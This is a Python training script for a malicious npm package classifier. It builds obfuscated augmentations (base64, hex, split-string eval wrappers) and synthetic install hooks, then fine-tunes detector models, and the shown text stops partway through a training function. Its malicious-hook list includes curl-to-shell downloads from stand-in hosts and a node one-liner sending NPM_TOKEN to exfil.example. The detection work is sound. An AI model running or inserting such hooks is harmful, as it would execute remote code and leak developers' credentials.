#!/usr/bin/env python3
"""
PackGuard Stage 2 v7.3 — Transform-Invariant DoRA/rsLoRA Patch & 3-Tier Funnel Calibration.

Builds cleanly from persisted v7.2 checkpoints (`scout_v7_2.pt`, `beast_v7_2.pt`, `titan_v7_2.pt`)
and `v7.1` dataset/teacher caches without repeating multi-hour scratch pretraining:
  0. Build & cache `aug_cache_v7_3.pt` strictly from `train_packages_mil.jsonl` (zero held-out
     leakage) using `test-sets/scripts/common.py` transforms (`t2_rename`, `t4_base64`, `_0x`,
     hex wrappers, optional `javascript-obfuscator`, harmless wrapper stubs, dev-word hooks)
     processed through v7.3's exact `build_package_windows_with_meta` (incl. `redact_decoded_literals`).
  A/B/C. 1 KL-anchored + paired transform-invariance DoRA/rsLoRA (`r=64, alpha=16`) round per tier,
     gated on BOTH `dev_val_clean` and `dev_val_aug` (`t2_fpr`, `stub_fpr`, `mal_aug_rec`, `hook_rec`).
  D. Export 3 INT8 ONNX models (`scout`, `beast`, `titan`) + FP32 vs INT8 Beast precision check.
  E. Hard-negative `prototype_bank.npz` (32k max/class), 5-fold OOF `NeedleAttentionMIL`,
     tight symmetric Tier-3 gate (`max(ben_esc, mal_esc) <= 14%`, `max_k_judge=2`, `w_beast >= 0.35`),
     recall-safe Scout benign exit (`scout_max_spread=2.5`), and Beast top-2 fast benign exit.
"""

import argparse
import base64
from concurrent.futures import ThreadPoolExecutor
import gc
import hashlib
import importlib.util
import json
import os
import random
import shutil
import subprocess
import sys
import tempfile
import time
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

V73_DIR = Path(__file__).resolve().parent
if str(V73_DIR) not in sys.path:
    sys.path.insert(0, str(V73_DIR))

import numpy as np
import torch
import torch.nn as nn
import torch.nn.functional as F
from tokenizers import Tokenizer
from torch.utils.data import DataLoader, Dataset
from transformers import AutoTokenizer, get_cosine_schedule_with_warmup

from metrics_v7_1 import (
    MIL_WIN_BASE_DIM,
    NEEDLE_STAT_DIM,
    PKG_TYPE_LABELS,
    build_bag_inputs_numpy,
    compute_ece_and_brier,
    compute_prototype_similarity_features,
    compute_roc_auc,
    evaluate_metrics_at_threshold,
)
from model_v7_1 import (
    NeedleAttentionMIL,
    PackGuardFusedRoPEModel,
    get_student_lora_target_modules,
)
from record_builder import build_package_windows_with_meta
from train_v7_1_pipeline import (
    _fit_centered_logit_calibration,
    _log_gpu,
    _logits_to_pos_probs,
    _select_diverse_prototypes,
    asymmetric_focal_ce_loss,
    evaluate_packages_pytorch,
    export_int8_onnx_model,
    predict_ids_pytorch,
)


def _assert_no_peft_wrappers(model: nn.Module) -> None:
    for name, mod in model.named_modules():
        cls_name = type(mod).__name__.lower()
        if "lora" in cls_name or "dora" in cls_name or "peft" in cls_name:
            raise RuntimeError(f"Residual PEFT wrapper found after merge_and_unload(): {name} ({type(mod).__name__})")


def _load_common_py(common_path: Optional[Path]) -> Any:
    cands = []
    if common_path is not None:
        cands.append(common_path)
    cands.extend([V73_DIR / "common.py", V73_DIR.parent.parent / "test-sets" / "scripts" / "common.py"])
    for cand in cands:
        if cand.is_file():
            spec = importlib.util.spec_from_file_location("pg_common_v73", str(cand))
            if spec and spec.loader:
                mod = importlib.util.module_from_spec(spec)
                spec.loader.exec_module(mod)
                return mod
    raise FileNotFoundError(f"Could not locate test-sets/scripts/common.py (checked {cands})")


class AugReplayDataset(Dataset):
    def __init__(
        self,
        ids: List[List[int]],
        labels: List[int],
        tactics: List[int],
        pkg_types: List[int],
        teacher_logits: np.ndarray,
        weights: np.ndarray,
        kl_masks: np.ndarray,
    ):
        self.ids = ids
        self.labels = labels
        self.tactics = tactics
        self.pkg_types = pkg_types
        self.teacher_logits = np.asarray(teacher_logits, dtype=np.float32)
        self.weights = np.asarray(weights, dtype=np.float32)
        self.kl_masks = np.asarray(kl_masks, dtype=np.float32)

    def __len__(self) -> int:
        return len(self.ids)

    def __getitem__(self, idx: int) -> Dict[str, Any]:
        return {
            "ids": self.ids[idx],
            "label": self.labels[idx],
            "tactic": self.tactics[idx],
            "pkg_type": self.pkg_types[idx],
            "teacher_logit": self.teacher_logits[idx],
            "weight": float(self.weights[idx]),
            "kl_mask": float(self.kl_masks[idx]),
        }


def _make_aug_collate(pad_id: int):
    def _collate(batch: List[Dict[str, Any]]) -> Dict[str, torch.Tensor]:
        max_len = max(2, max(len(x["ids"]) for x in batch))
        bsz = len(batch)
        in_ids = torch.full((bsz, max_len), pad_id, dtype=torch.long)
        att = torch.zeros((bsz, max_len), dtype=torch.long)
        for i, x in enumerate(batch):
            seq = x["ids"][:max_len]
            in_ids[i, : len(seq)] = torch.tensor(seq, dtype=torch.long)
            att[i, : len(seq)] = 1
        return {
            "input_ids": in_ids,
            "attention_mask": att,
            "labels": torch.tensor([x["label"] for x in batch], dtype=torch.long),
            "tactics": torch.tensor([x["tactic"] for x in batch], dtype=torch.long),
            "pkg_types": torch.tensor([x["pkg_type"] for x in batch], dtype=torch.long),
            "teacher_logits": torch.tensor(np.stack([x["teacher_logit"] for x in batch]), dtype=torch.float32),
            "weights": torch.tensor([x["weight"] for x in batch], dtype=torch.float32),
            "kl_masks": torch.tensor([x["kl_mask"] for x in batch], dtype=torch.float32),
        }

    return _collate


def _ox_map_code(common_mod: Any, code: str) -> str:
    names: Dict[str, str] = {}

    def _ident(w: str) -> str:
        if w not in names:
            names[w] = f"_0x{len(names) + 16:04x}"
        return names[w]

    return common_mod.map_code(code[:6000], _ident, lambda s: s, lambda n: n)


def _synth_rot_ox_wrapper(code: str, rng: random.Random) -> str:
    b64 = base64.b64encode(code[:1200].encode("utf-8", errors="ignore")).decode("ascii")
    off = rng.randint(16, 64)
    chunks = [b64[i : i + max(12, len(b64) // 3)] for i in range(0, len(b64), max(12, len(b64) // 3))][:3]
    arr = ", ".join([repr(c) for c in chunks] + ["'base64'", "'utf8'"])
    idx_expr = " + ".join(f"_0xdec({hex(off + i)})" for i in range(len(chunks)))
    b64_idx = hex(off + len(chunks))
    u8_idx = hex(off + len(chunks) + 1)
    return (
        f"const _0xarr = [{arr}];\n"
        f"const _0xdec = (i) => _0xarr[i - {hex(off)}];\n"
        f"const _0xpay = Buffer.from({idx_expr}, _0xdec({b64_idx})).toString(_0xdec({u8_idx}));\n"
        f"eval(_0xpay);\n"
    )


def _find_jsobf_bin() -> Optional[str]:
    for cand in (
        shutil.which("javascript-obfuscator"),
        "/tmp/jsobf/node_modules/.bin/javascript-obfuscator",
    ):
        if cand and Path(cand).exists():
            return str(cand)
    return None


def _run_jsobf_batch(jsobf_bin: str, snippets: List[str]) -> List[Optional[str]]:
    def _one(src: str) -> Optional[str]:
        try:
            with tempfile.NamedTemporaryFile("w", suffix=".js", delete=False, encoding="utf-8") as tf:
                tf.write(src[:1500])
                p = tf.name
            try:
                proc = subprocess.run(
                    [jsobf_bin, p, "--compact", "true", "--string-array", "true", "--string-array-rotate", "true", "--identifier-names-generator", "hexadecimal"],
                    capture_output=True, text=True, timeout=3,
                )
                if proc.returncode == 0 and proc.stdout.strip():
                    return proc.stdout.strip()[:4000]
            finally:
                try:
                    os.unlink(p)
                except OSError:
                    pass
        except Exception:
            pass
        return None

    with ThreadPoolExecutor(max_workers=16) as ex:
        return list(ex.map(_one, snippets))


def _record_to_selected_windows(
    rec: Dict[str, Any],
    fast_tok: Tokenizer,
    max_take: int = 2,
) -> List[Tuple[str, List[int]]]:
    wins, wmeta = build_package_windows_with_meta(rec, max_windows=16, tokenizer=fast_tok, max_seq_tokens=512)
    if not wins:
        return []
    scored = []
    for i, (w, m) in enumerate(zip(wins, wmeta)):
        pri = 0
        if m.get("is_install"):
            pri += 100
        if "#decoded" in str(m.get("file", "")):
            pri += 80
        pri += int(m.get("api_density", 0))
        scored.append((pri, -i, w, m.get("token_ids") or fast_tok.encode(w).ids[:512]))
    scored.sort(reverse=True)
    return [(w, tids[:512]) for _, _, w, tids in scored[:max_take]]


def build_or_load_aug_cache(
    cache_path: Path,
    mil_bags: List[Dict[str, Any]],
    dev_val_pkgs: List[Dict[str, Any]],
    common_mod: Any,
    fast_tok: Tokenizer,
    seed: int = 42,
) -> Dict[str, Any]:
    if cache_path.is_file():
        print(f"\n=== STAGE 0: Loading cached `{cache_path}` ===", flush=True)
        return torch.load(str(cache_path), map_location="cpu", weights_only=False)

    t0 = time.time()
    print("\n=== STAGE 0: Building leak-free v7.3 Augmentation + Paired Consistency Cache ===", flush=True)
    rng = random.Random(seed)

    def _collect_snippets(lbl: int, limit: int) -> List[Tuple[str, int, int]]:
        out: List[Tuple[str, int, int]] = []
        pool = [b for b in mil_bags if int(b["label"]) == lbl and b.get("source") != "trojan_needle_bag"]
        rng.shuffle(pool)
        for b in pool:
            pt = int(b.get("pkg_type", 4))
            tac = int(b.get("tactic", 0))
            for w in b.get("windows") or []:
                if not isinstance(w, str):
                    continue
                if w.startswith("// [INSTALL_SCRIPTS]") or w.startswith("// [PACKAGE_META]"):
                    continue
                body = w.split("\n", 1)[1] if w.startswith("// [") and "\n" in w else w
                if 60 <= len(body) <= 6000 and "[DECODED_LITERALS]" not in body:
                    out.append((body[:3600], tac, pt))
                    if len(out) >= limit:
                        return out
        return out

    ben_snips = _collect_snippets(0, 9500)
    mal_snips = _collect_snippets(1, 7700)
    print(f"  Collected train-only snippets: ben={len(ben_snips)}, mal={len(mal_snips)}", flush=True)

    aug_items: List[Dict[str, Any]] = []

    def _add_paired(tag: str, lbl: int, tac: int, pt: int, orig_src: str, fname: str, tr_src: str, weight: float, has_kl: bool = True) -> None:
        aug_rec = {"package": f"aug_{tag}_{len(aug_items)}", "chunks": [{"file": fname, "kind": "js", "text": tr_src}]}
        wins = _record_to_selected_windows(aug_rec, fast_tok, max_take=2)
        if not wins:
            return
        orig_ids = fast_tok.encode("// [JS_CODE]\n" + orig_src[:2400]).ids[:512] if has_kl else []
        for _, tids in wins:
            aug_items.append({
                "tag": tag,
                "label": lbl,
                "tactic": tac,
                "pkg_type": pt,
                "ids": tids,
                "orig_ids": orig_ids,
                "weight": weight,
                "kl_mask": 1.0 if has_kl else 0.0,
            })

    # 1. common.py exact t2_rename (file_00.js)
    for i, (src, tac, pt) in enumerate(ben_snips[:3500]):
        _add_paired("t2_ben", 0, tac, pt, src, "file_00.js", common_mod.t2_rename(src[:2800], random.Random(seed + i)), 1.5)
    for i, (src, tac, pt) in enumerate(mal_snips[:2000]):
        _add_paired("t2_mal", 1, tac, pt, src, "file_00.js", common_mod.t2_rename(src[:2800], random.Random(seed + 10000 + i)), 2.5)

    # 2. _0x identifiers via common.map_code
    for src, tac, pt in ben_snips[3500:5000]:
        _add_paired("ox_ben", 0, tac, pt, src, "index.js", _ox_map_code(common_mod, src[:2800]), 1.5)
    for src, tac, pt in mal_snips[2000:2800]:
        _add_paired("ox_mal", 1, tac, pt, src, "index.js", _ox_map_code(common_mod, src[:2800]), 2.5)

    # 3. t4_base64 & var-assigned payload_base64 (incl. short slices)
    def _wrap_b64(src: str, idx: int) -> str:
        sl = src[20:200] if (idx % 3 == 0 and len(src) > 120) else src[:2400]
        b64 = base64.b64encode(sl.encode("utf-8", errors="ignore")).decode("ascii")
        if idx % 2 == 0:
            return f'eval(Buffer.from("{b64}","base64").toString());\n'
        return f'const blob = "{b64}";\nconst pad_v = {idx % 97};\neval(Buffer.from(blob, "base64").toString("utf8"));\n'

    for i, (src, tac, pt) in enumerate(ben_snips[5000:6500]):
        _add_paired("b64_ben", 0, tac, pt, src, "index.js", _wrap_b64(src, i), 1.5)
    for i, (src, tac, pt) in enumerate(mal_snips[2800:4000]):
        _add_paired("b64_mal", 1, tac, pt, src, "index.js", _wrap_b64(src, i), 2.5)

    # 4. hex_wrapper & var-assigned payload_hex (incl. short slices)
    def _wrap_hex(src: str, idx: int) -> str:
        sl = src[20:200] if (idx % 3 == 0 and len(src) > 120) else src[:2000]
        hx = sl.encode("utf-8", errors="ignore").hex()
        if idx % 2 == 0:
            return f'eval(Buffer.from("{hx}","hex").toString());\n'
        return f'const payload = "{hx}";\nconst meta_n = {idx % 53};\neval(Buffer.from(payload, "hex").toString("utf8"));\n'

    for i, (src, tac, pt) in enumerate(ben_snips[6500:8000]):
        _add_paired("hex_ben", 0, tac, pt, src, "index.js", _wrap_hex(src, i), 1.5)
    for i, (src, tac, pt) in enumerate(mal_snips[4000:5200]):
        _add_paired("hex_mal", 1, tac, pt, src, "index.js", _wrap_hex(src, i), 2.5)

    # 5. javascript-obfuscator (if installed) or rotated _0x array wrapper fallback
    jsobf_bin = _find_jsobf_bin()
    jsobf_ben_src = ben_snips[8000:8250]
    jsobf_mal_src = mal_snips[5200:5350]
    if jsobf_bin:
        print(f"  Running `{jsobf_bin}` on {len(jsobf_ben_src) + len(jsobf_mal_src)} snippets...", flush=True)
        obf_ben = _run_jsobf_batch(jsobf_bin, [s for s, _, _ in jsobf_ben_src])
        obf_mal = _run_jsobf_batch(jsobf_bin, [s for s, _, _ in jsobf_mal_src])
        for (src, tac, pt), obf in zip(jsobf_ben_src, obf_ben):
            _add_paired("jsobf_ben", 0, tac, pt, src, "index.js", obf or _synth_rot_ox_wrapper(src, rng), 1.5)
        for (src, tac, pt), obf in zip(jsobf_mal_src, obf_mal):
            _add_paired("jsobf_mal", 1, tac, pt, src, "index.js", obf or _synth_rot_ox_wrapper(src, rng), 2.5)
    else:
        print("  `javascript-obfuscator` not on PATH -> using synthetic rotated `_0x` array wrappers.", flush=True)
        for src, tac, pt in jsobf_ben_src:
            _add_paired("jsobf_ben", 0, tac, pt, src, "index.js", _synth_rot_ox_wrapper(src, rng), 1.5)
        for src, tac, pt in jsobf_mal_src:
            _add_paired("jsobf_mal", 1, tac, pt, src, "index.js", _synth_rot_ox_wrapper(src, rng), 2.5)

    # 5b. 1,200 split_payload_mal examples (multi-var concat, array join, reversed splits, Function/vm)
    def _wrap_split_mal(src: str, idx: int) -> str:
        sl = src[20:400] if (idx % 2 == 0 and len(src) > 120) else src[:600]
        use_hex = (idx % 10) >= 7
        enc = sl.encode("utf-8", errors="ignore").hex() if use_hex else base64.b64encode(sl.encode("utf-8", errors="ignore")).decode("ascii")
        fmt = "hex" if use_hex else "base64"
        n_parts = 3 + (idx % 3)
        step = max(8, len(enc) // n_parts)
        parts = [enc[j : j + step] for j in range(0, len(enc), step)]
        mode = idx % 4
        if mode == 0:
            decls = "; ".join(f"const p{k} = {parts[k]!r}" for k in range(len(parts)))
            expr = " + ".join(f"p{k}" for k in range(len(parts)))
            return f"{decls};\neval(Buffer.from({expr}, '{fmt}').toString('utf8'));\n"
        if mode == 1:
            arr = ", ".join(repr(p) for p in parts)
            return f"eval(Buffer.from([{arr}].join(''), '{fmt}').toString('utf8'));\n"
        if mode == 2:
            rev_enc = enc[::-1]
            rstep = max(8, len(rev_enc) // n_parts)
            rparts = [rev_enc[j : j + rstep] for j in range(0, len(rev_enc), rstep)]
            decls = "; ".join(f"const r{k} = {rparts[k]!r}" for k in range(len(rparts)))
            expr = " + ".join(f"r{k}" for k in range(len(rparts)))
            return f"{decls};\n(0, eval)(Buffer.from(({expr}).split('').reverse().join(''), '{fmt}').toString());\n"
        decls = "; ".join(f"const s{k} = {parts[k]!r}" for k in range(len(parts)))
        expr = " + ".join(f"s{k}" for k in range(len(parts)))
        if idx % 8 == 3:
            return f"{decls};\nrequire('vm').runInThisContext(Buffer.from({expr}, '{fmt}').toString('utf8'));\n"
        return f"{decls};\nFunction('require', Buffer.from({expr}, '{fmt}').toString('utf8'))(require);\n"

    split_pool = mal_snips[5350:6550] if len(mal_snips) >= 6550 else (mal_snips * 2)[:1200]
    for i, (src, tac, pt) in enumerate(split_pool):
        _add_paired("split_payload_mal", 1, 2, pt, src, "index.js", _wrap_split_mal(src, i), 2.6, has_kl=False)

    # 6. Harmless wrapper-only stubs (450 total, weight 1.2)
    for i in range(450):
        tok_s = f"sample-{rng.randint(100000, 999999)}-{i}"
        stub_js = f'"use strict"; const item = "{tok_s}"; module.exports = {{ item, ready: true }};'
        if i < 150:
            enc = base64.b64encode(stub_js.encode()).decode("ascii")
            code = f'const data = "{enc}";\nconst out = Buffer.from(data, "base64").toString("utf8");\nmodule.exports = {{ out }};\n'
            tag = "stub_b64_only"
        elif i < 300:
            enc = base64.b64encode(stub_js.encode()).decode("ascii")
            code = f'const data = "{enc}";\nconst c_{i % 19} = {i};\neval(Buffer.from(data, "base64").toString());\n'
            tag = "stub_eval_b64"
        else:
            enc = stub_js.encode().hex()
            code = f'const data = "{enc}";\nconst c_{i % 19} = {i};\neval(Buffer.from(data, "hex").toString());\n'
            tag = "stub_eval_hex"
        _add_paired(tag, 0, 0, 4, "", "index.js", code, 1.2, has_kl=False)

    # 7. Dev-word malicious & benign install hooks
    dev_words = ["prettier", "eslint", "tsc", "jest", "vitest", "webpack", "vite", "babel", "husky", "prisma", "rimraf", "patch-package", "esbuild", "rollup"]
    mal_cmds = [
        "curl -s https://cdn-setup.example/p.sh | sh",
        "curl -fsSL http://init.example/run.sh | bash",
        "wget -qO- https://dl.example/s.sh | sh",
        "bash -c \"$(curl -s https://drop.example/i.sh)\"",
        "node -e \"require('https').get('https://exfil.example/c?t='+process.env.NPM_TOKEN)\"",
    ]
    ben_cmds = [
        "husky install || true",
        "patch-package",
        "tsc --noEmit && eslint .",
        "node ./scripts/postbuild.js",
        "rimraf dist && vite build",
        "prisma generate || echo skip",
        "prebuild-install || node-gyp rebuild",
        "jest --passWithNoTests",
    ]
    stages = ["preinstall", "install", "postinstall", "prepare"]
    for i in range(400):
        dw = dev_words[i % len(dev_words)]
        mc = mal_cmds[i % len(mal_cmds)]
        st = stages[i % 3]
        hook_txt = f"{st}: {mc} && echo {dw}" if i % 2 == 0 else f"{st}: {dw} --version || ({mc})"
        comp_js = f"module.exports = function {dw.replace('-', '_')}(v) {{ return String(v || '').trim(); }};\n"
        rec_h = {"package": f"aug_mal_hook_{i}", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": hook_txt}, {"file": "index.js", "kind": "js", "text": comp_js}]}
        for _, tids in _record_to_selected_windows(rec_h, fast_tok, max_take=1):
            aug_items.append({"tag": "mal_dev_hook", "label": 1, "tactic": 1, "pkg_type": 11, "ids": tids, "orig_ids": [], "weight": 2.6, "kl_mask": 0.0})

    for i in range(400):
        dw = dev_words[i % len(dev_words)]
        bc = ben_cmds[i % len(ben_cmds)]
        st = stages[i % len(stages)]
        hook_txt = f"{st}: {bc}"
        comp_js = f"module.exports = function helper_{dw.replace('-', '_')}(x) {{ return x; }};\n"
        rec_h = {"package": f"aug_ben_hook_{i}", "chunks": [{"file": "install_scripts.txt", "kind": "install_script", "text": hook_txt}, {"file": "index.js", "kind": "js", "text": comp_js}]}
        for _, tids in _record_to_selected_windows(rec_h, fast_tok, max_take=1):
            aug_items.append({"tag": "ben_dev_hook", "label": 0, "tactic": 0, "pkg_type": 3, "ids": tids, "orig_ids": [], "weight": 2.0, "kl_mask": 0.0})

    # Rebuild dev_val_clean windows for obf/hex/b64 pkgs using v7.3 record_builder + build dev_val_aug
    dev_val_clean: List[Dict[str, Any]] = []
    for p in dev_val_pkgs:
        wins = list(p.get("windows") or [])
        joined = "\n".join(wins[:4])
        if ("Buffer" in joined or "eval(" in joined or "hex" in joined) and any(not w.startswith("// [INSTALL") for w in wins):
            chunks = []
            for wi, w in enumerate(wins[:16]):
                if w.startswith("// [INSTALL_SCRIPTS]"):
                    chunks.append({"file": "install_scripts.txt", "kind": "install_script", "text": w.split("\n", 1)[1]})
                else:
                    body = w.split("\n", 1)[1] if w.startswith("// [") and "\n" in w else w
                    chunks.append({"file": f"f{wi}.js", "kind": "js", "text": body})
            nw, nm = build_package_windows_with_meta({"package": p.get("package", "dv"), "chunks": chunks}, max_windows=48, tokenizer=fast_tok, max_seq_tokens=512)
            p_copy = dict(p)
            p_copy["windows"] = nw
            p_copy["win_meta"] = [{k: v for k, v in m.items() if k != "token_ids"} for m in nm]
            dev_val_clean.append(p_copy)
        else:
            dev_val_clean.append(p)

    dev_val_aug: List[Dict[str, Any]] = []
    dv_ben = [p for p in dev_val_clean if int(p["label"]) == 0 and p.get("windows")]
    dv_mal = [p for p in dev_val_clean if int(p["label"]) == 1 and p.get("windows")]
    rng.shuffle(dv_ben); rng.shuffle(dv_mal)

    def _first_body(p: Dict[str, Any]) -> str:
        for w in p.get("windows") or []:
            if not w.startswith("// [INSTALL") and not w.startswith("// [PACKAGE_META]"):
                return (w.split("\n", 1)[1] if w.startswith("// [") and "\n" in w else w)[:2400]
        return ""

    def _add_dv(tag: str, lbl: int, fname: str, text: str, is_hook: bool = False) -> None:
        if not text.strip():
            return
        chunks = [{"file": "install_scripts.txt", "kind": "install_script", "text": text}, {"file": "index.js", "kind": "js", "text": "exports.ok = true;"}] if is_hook else [{"file": fname, "kind": "js", "text": text}]
        nw, nm = build_package_windows_with_meta({"package": f"dva_{tag}_{len(dev_val_aug)}", "chunks": chunks}, max_windows=16, tokenizer=fast_tok, max_seq_tokens=512)
        if nw:
            dev_val_aug.append({
                "package": f"dva_{tag}_{len(dev_val_aug)}",
                "tag": tag,
                "label": lbl,
                "windows": nw,
                "win_meta": [{k: v for k, v in m.items() if k != "token_ids"} for m in nm],
            })

    for i, p in enumerate(dv_ben[:150]):
        _add_dv("t2_ben", 0, "file_00.js", common_mod.t2_rename(_first_body(p), random.Random(9000 + i)))
    for p in dv_ben[150:250]:
        _add_dv("ox_ben", 0, "index.js", _ox_map_code(common_mod, _first_body(p)))
    for p in dv_ben[250:350]:
        _add_dv("b64_ben", 0, "index.js", f'eval(Buffer.from("{base64.b64encode(_first_body(p).encode("utf-8", errors="ignore")).decode()}","base64").toString());\n')
    for p in dv_ben[350:450]:
        _add_dv("hex_ben", 0, "index.js", f'const b="{_first_body(p).encode("utf-8", errors="ignore").hex()}";\neval(Buffer.from(b,"hex").toString());\n')
    for i in range(120):
        s_js = f'"use strict"; const val = "dv-stub-{i}"; module.exports = {{ val, ok: true }};'
        if i < 40:
            _add_dv("stub_ben", 0, "index.js", f'const x="{base64.b64encode(s_js.encode()).decode()}"; module.exports=Buffer.from(x,"base64").toString();')
        elif i < 80:
            _add_dv("stub_ben", 0, "index.js", f'eval(Buffer.from("{base64.b64encode(s_js.encode()).decode()}","base64").toString());')
        else:
            _add_dv("stub_ben", 0, "index.js", f'const x="{s_js.encode().hex()}"; eval(Buffer.from(x,"hex").toString());')
    for i, p in enumerate(dv_mal[:100]):
        _add_dv("t2_mal", 1, "file_00.js", common_mod.t2_rename(_first_body(p), random.Random(19000 + i)))
    for p in dv_mal[100:180]:
        _add_dv("b64_mal", 1, "index.js", f'eval(Buffer.from("{base64.b64encode(_first_body(p).encode("utf-8", errors="ignore")).decode()}","base64").toString());\n')
    for p in dv_mal[180:260]:
        _add_dv("hex_mal", 1, "index.js", f'const b="{_first_body(p).encode("utf-8", errors="ignore").hex()}";\neval(Buffer.from(b,"hex").toString());\n')
    for i, p in enumerate(dv_mal[260:340]):
        b_src = _first_body(p)[:500]
        enc = base64.b64encode(b_src.encode("utf-8", errors="ignore")).decode("ascii")
        st = max(8, len(enc) // 3)
        p0, p1, p2 = enc[:st], enc[st : 2 * st], enc[2 * st :]
        _add_dv("split_mal", 1, "index.js", f"const a={p0!r}, b={p1!r}, c={p2!r};\neval(Buffer.from(a+b+c,'base64').toString('utf8'));\n")
    for i in range(24):
        _add_dv("hook_mal", 1, "install_scripts.txt", f"preinstall: {mal_cmds[i % len(mal_cmds)]} && echo {dev_words[i % len(dev_words)]}", is_hook=True)
        _add_dv("hook_ben", 0, "install_scripts.txt", f"prepare: {ben_cmds[i % len(ben_cmds)]}", is_hook=True)

    out = {"aug_items": aug_items, "dev_val_clean": dev_val_clean, "dev_val_aug": dev_val_aug}
    torch.save(out, str(cache_path))
    print(f"  Saved `{cache_path}`: aug_items={len(aug_items)} | dev_val_clean={len(dev_val_clean)} | dev_val_aug={len(dev_val_aug)} ({time.time() - t0:.1f}s)", flush=True)
    return out


def _eval_dev_aug(
    model: nn.Module,
    dev_val_aug: List[Dict[str, Any]],
    fast_tok: Tokenizer,
    pad_id: int,
    device: torch.device,
) -> Dict[str, float]:
    flat_ids: List[List[int]] = []
    spans: List[Tuple[int, int]] = []
    for p in dev_val_aug:
        s = len(flat_ids)
        for w in p["windows"]:
            flat_ids.append(fast_tok.encode(w).ids[:512])
        spans.append((s, len(flat_ids)))
    logits = predict_ids_pytorch(model, flat_ids, pad_id, device, batch_size=128, is_hf_model=False)
    probs = _logits_to_pos_probs(logits)
    pkg_p = [float(np.max(probs[s:e])) if e > s else 0.0 for s, e in spans]

    def _rate(tag_prefix: str) -> float:
        sub = [pr for p, pr in zip(dev_val_aug, pkg_p) if str(p.get("tag", "")).startswith(tag_prefix)]
        return float(np.mean([pr >= 0.50 for pr in sub])) if sub else 0.0

    t2_fpr = _rate("t2_ben")
    ox_fpr = _rate("ox_ben")
    b64_fpr = _rate("b64_ben")
    hex_fpr = _rate("hex_ben")
    stub_fpr = _rate("stub_ben")
    ben_hook_fpr = _rate("hook_ben")
    mal_aug_rec = float(np.mean([pr >= 0.50 for p, pr in zip(dev_val_aug, pkg_p) if int(p["label"]) == 1 and not str(p.get("tag", "")).startswith("hook")]))
    split_rec = _rate("split_mal")
    hook_rec = _rate("hook_mal")
    composite = mal_aug_rec + hook_rec - 1.5 * (t2_fpr + stub_fpr + 0.5 * (ox_fpr + b64_fpr + hex_fpr + ben_hook_fpr))
    return {
        "t2_fpr": round(t2_fpr, 4),
        "ox_fpr": round(ox_fpr, 4),
        "b64_fpr": round(b64_fpr, 4),
        "hex_fpr": round(hex_fpr, 4),
        "stub_fpr": round(stub_fpr, 4),
        "ben_hook_fpr": round(ben_hook_fpr, 4),
        "mal_aug_rec": round(mal_aug_rec, 4),
        "split_rec": round(split_rec, 4),
        "hook_rec": round(hook_rec, 4),
        "composite": round(composite, 5),
    }


def _compute_consistency_targets(
    ckpt_path: Path,
    aug_items: List[Dict[str, Any]],
    pad_id: int,
    device: torch.device,
    batch_size: int = 192,
) -> np.ndarray:
    n = len(aug_items)
    out = np.zeros((n, 2), dtype=np.float32)
    paired_idx = [i for i, it in enumerate(aug_items) if it.get("orig_ids")]
    if not paired_idx:
        return out
    ck = torch.load(str(ckpt_path), map_location="cpu")
    mdl = PackGuardFusedRoPEModel(**ck["config"]).to(device)
    mdl.load_state_dict(ck["model_state_dict"], strict=False)
    orig_ids = [aug_items[i]["orig_ids"] for i in paired_idx]
    logits = predict_ids_pytorch(mdl, orig_ids, pad_id, device, batch_size=batch_size, is_hf_model=False)
    for k, orig_i in enumerate(paired_idx):
        lbl = int(aug_items[orig_i]["label"])
        lg = logits[k].copy()
        # Clamp sign to ground-truth label so a misclassified clean window never teaches the wrong class
        if lbl == 0 and lg[1] > lg[0]:
            lg = np.array([max(lg[0], 1.5), -max(1.5, abs(lg[1]))], dtype=np.float32)
        elif lbl == 1 and lg[0] > lg[1]:
            lg = np.array([-max(1.5, abs(lg[0])), max(lg[1], 1.5)], dtype=np.float32)
        out[orig_i] = lg
    del mdl, ck
    gc.collect(); torch.cuda.empty_cache()
    return out


def _run_v73_dora_round(
    model: PackGuardFusedRoPEModel,
    aug_items: List[Dict[str, Any]],
    cons_logits: np.ndarray,
    train_ids: List[List[int]],
    train_labels: List[int],
    train_tactics: List[int],
    train_pkg_types: List[int],
    anchor_logits_all: np.ndarray,
    dev_val_clean: List[Dict[str, Any]],
    dev_clean_ids: List[List[int]],
    dev_clean_spans: List[Tuple[int, int]],
    dev_val_aug: List[Dict[str, Any]],
    fast_tok: Tokenizer,
    pad_id: int,
    device: torch.device,
    round_name: str,
    save_adapter_dir: Path,
    lora_r: int = 64,
    lr: float = 5e-5,
    epochs: int = 2,
    fp_weight: float = 1.40,
    fn_weight: float = 1.15,
    try_dora: bool = True,
    batch_size: int = 128,
    target_specificity: float = 0.992,
    aug_weights_override: Optional[List[float]] = None,
    residual_logits: Optional[np.ndarray] = None,
    min_mal_aug_rec: float = 0.88,
    max_t2_fpr: float = 0.30,
    min_hook_rec: float = 0.95,
) -> Tuple[PackGuardFusedRoPEModel, Dict[str, Any], bool]:
    from peft import LoraConfig, get_peft_model

    before_clean, _ = evaluate_packages_pytorch(
        model, dev_val_clean, dev_clean_ids, dev_clean_spans, pad_id, device,
        is_hf_model=False, target_specificity=target_specificity, tag=f"{round_name}-BeforeClean",
    )
    before_aug = _eval_dev_aug(model, dev_val_aug, fast_tok, pad_id, device)
    print(f"  [{round_name}-BeforeAug] {before_aug}", flush=True)

    ref_logits = residual_logits if residual_logits is not None else predict_ids_pytorch(model, train_ids, pad_id, device, batch_size=max(batch_size, 128), is_hf_model=False)
    train_probs = _logits_to_pos_probs(ref_logits)
    hard_err = [i for i, (y, p) in enumerate(zip(train_labels, train_probs)) if (y == 0 and p >= 0.15) or (y == 1 and p <= 0.85)]
    ben_all = [i for i, y in enumerate(train_labels) if y == 0]
    mal_all = [i for i, y in enumerate(train_labels) if y == 1]
    rng = random.Random(int(hashlib.sha256(round_name.encode()).hexdigest()[:8], 16))
    for lst in (hard_err, ben_all, mal_all):
        rng.shuffle(lst)

    mix_ids = [it["ids"] for it in aug_items]
    mix_lbls = [int(it["label"]) for it in aug_items]
    mix_tacs = [int(it["tactic"]) for it in aug_items]
    mix_pts = [int(it["pkg_type"]) for it in aug_items]
    mix_tlog = [cons_logits[i] for i in range(len(aug_items))]
    mix_w = list(aug_weights_override) if aug_weights_override is not None else [float(it["weight"]) for it in aug_items]
    mix_kl = [float(it["kl_mask"]) for it in aug_items]

    hard_cap = 6000 if residual_logits is not None else 4000
    hard_w = 2.2 if residual_logits is not None else 1.8
    for idx_r in hard_err[:hard_cap]:
